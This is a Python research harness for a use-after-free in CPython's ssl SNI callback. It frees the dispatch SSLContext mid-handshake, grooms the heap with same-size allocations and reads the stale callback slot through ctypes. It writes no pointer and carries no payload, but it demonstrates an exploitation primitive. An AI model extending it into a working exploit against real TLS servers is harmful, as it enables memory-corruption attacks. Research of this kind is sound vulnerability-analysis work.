#!/usr/bin/env python3
"""Bounded grooming probe for CVE-2026-19445 (plain builds only).

Question: after the SNI callback swaps SSLSocket.context and frees the last
reference to the dispatch PySSLContext, does a per-host SSLContext created by
the certificate-selection callback naturally reuse that obmalloc chunk, so
that the stale set_sni_cb slot at offset 40 holds a live Python callable?

No pointer is written by this harness. It only reads the slot (ctypes.string_at)
and prints markers. Modes:
  baseline       pre-created leaf context (known NULL slot)
  perhost        callback creates per-host context after the swap and applies it
  perhostcache   callback creates per-host context after the swap, caches it,
                 leaves the socket on the pre-created leaf context
  retain         dispatch context retained (control)

The pinned 3.14.8 build is ASan-instrumented; its deliberate ctypes slot read
is itself a UAF there. Use the fixed/retained controls in run-all.sh instead.
"""
import argparse
import ctypes
import gc
import os
import ssl
import sys
import weakref

HERE = os.path.dirname(os.path.abspath(__file__))
CERT = os.path.join(HERE, "cert.pem")
KEY = os.path.join(HERE, "key.pem")
SET_SNI_CB_OFFSET = 40
RETAINED = []
CACHE = []
STALE_ADDR = 0


def peek():
    return ctypes.string_at(STALE_ADDR + SET_SNI_CB_OFFSET, 8)[::-1].hex()
def chunk():
    return " ".join(ctypes.string_at(STALE_ADDR + off, 8)[::-1].hex()
                    for off in range(0, 152, 8))



def main():
    global STALE_ADDR
    p = argparse.ArgumentParser()
    p.add_argument("--label", default="groom")
    p.add_argument("--mode", choices=("baseline", "perhost", "perhostcache",
                                      "retain"), default="baseline")
    p.add_argument("--count", type=int, default=1,
                   help="per-host contexts to allocate in the callback")
    p.add_argument("--groom-after", type=int, default=0,
                   help="plain-build only: allocate N per-host contexts after free")
    p.add_argument("--groom-kind", choices=("ctx", "bytes", "str"),
                   default="ctx", help="post-free allocation size class")
    p.add_argument("--no-hrr", action="store_true")
    args = p.parse_args()

    leaf = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    leaf.load_cert_chain(CERT, KEY)
    calls = []
    per_alloc = []

    def groom_after(n):
        if not calls:
            return
        name = calls[0]
        print("CANDIDATE_IDS leaf=%#x client=%#x server=%#x stale=%#x"
              % (id(leaf), id(client_ctx), id(server.context), STALE_ADDR),
              flush=True)
        for i in range(n):
            if args.groom_kind == "ctx":
                obj = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
                obj.load_cert_chain(CERT, KEY)
                obj.sni_callback = per_callback
            elif args.groom_kind == "bytes":
                obj = (name.encode() * 20)[:119]
            else:
                obj = (name * 20)[:111]
            CACHE.append(obj)
            per_alloc.append((id(obj), None))
            if id(obj) == STALE_ADDR:
                print(f"AFTER_FREE_REUSE_AT={i}", flush=True)
                print("AFTER_FREE_SLOT=0x" + peek(), flush=True)

    def per_callback(sock, name, ctx):
        print("PER_CB_CALLED name=" + repr(name), flush=True)

    def make_dispatch():
        dispatch = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        dispatch.load_cert_chain(CERT, KEY)
        if not args.no_hrr:
            dispatch.set_ecdh_curve("secp384r1")

        def sni_cb(sock, name, ctx):
            calls.append(name)
            print("FIRST_CB_CALLED name=" + repr(name), flush=True)
            sock.context = leaf           # drops last dispatch reference
            print("SLOT_IN_CB_AFTER_SWAP=0x" + peek(), flush=True)
            print("CB_AFTER_SWAP_DISPATCH_DEAD=" + str(dispatch_ref() is None),
                  flush=True)
            if args.mode in ("perhost", "perhostcache"):
                # Per-hostname certificate-selection pattern: build fresh
                # SSLContext objects after the free, same obmalloc size class.
                for i in range(args.count):
                    per = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
                    per.load_cert_chain(CERT, KEY)
                    per.sni_callback = per_callback
                    CACHE.append(per)
                    per_alloc.append((id(per), id(per.sni_callback)))
                    if id(per) == STALE_ADDR or i == args.count - 1:
                        print(f"PER_HOST_ADDR[{i}]={id(per):#x}", flush=True)
                        print(f"SLOT_IN_CB_AFTER_PER[{i}]=0x" + peek(),
                              flush=True)
                if args.mode == "perhost" and CACHE:
                    sock.context = CACHE[-1]

        dispatch.sni_callback = sni_cb
        return dispatch

    dispatch = make_dispatch()
    STALE_ADDR = id(dispatch)
    dispatch_ref = weakref.ref(dispatch)
    sin, sout = ssl.MemoryBIO(), ssl.MemoryBIO()
    server = dispatch.wrap_bio(sin, sout, server_side=True)
    if args.mode == "retain":
        RETAINED.append(dispatch)
    del dispatch
    gc.collect()

    client_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    client_ctx.check_hostname = False
    client_ctx.verify_mode = ssl.CERT_NONE
    c_in, c_out = ssl.MemoryBIO(), ssl.MemoryBIO()
    client = client_ctx.wrap_bio(c_in, c_out, server_hostname="localhost")
    gc.collect()
    print(f"LABEL={args.label}", flush=True)
    print(f"MODE={args.mode}", flush=True)
    print(f"STALE_OBJECT_ADDR={STALE_ADDR:#x}", flush=True)
    print(f"DISPATCH_DEAD_BEFORE_HANDSHAKE={dispatch_ref() is None}", flush=True)
    slot = b"\x00" * 8
    dumped = False
    for _ in range(12):
        for obj, out, peer_in in ((client, c_out, sin), (server, sout, c_in)):
            try:
                obj.do_handshake()
            except ssl.SSLWantReadError:
                pass
            if not dumped and dispatch_ref() is None:
                print("PUMP_DEAD=True", flush=True)
                print("PUMP_SLOT=0x" + peek(), flush=True)
                if args.groom_after:
                    groom_after(args.groom_after)
                slot = bytes.fromhex(peek())
                print("SLOT_BYTES_BEFORE_SECOND_CH=0x" + slot[::-1].hex(),
                      flush=True)
                dumped = True
            if out.pending:
                peer_in.write(out.read())
    print(f"SNI_CALLS={len(calls)}", flush=True)
    print(f"PER_ALLOCATIONS={len(per_alloc)}", flush=True)
    reuse = [addr for addr, _ in per_alloc if addr == STALE_ADDR]
    print(f"REUSE_COUNT={len(reuse)}", flush=True)
    for addr, cb in per_alloc:
        if addr == STALE_ADDR:
            print(f"SLOT_EQUALS_PER_CB={int.from_bytes(slot, 'little') == cb}",
                  flush=True)
    print(f"CIPHER={client.cipher()[0]}", flush=True)
    print("HANDSHAKE_OK=True", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
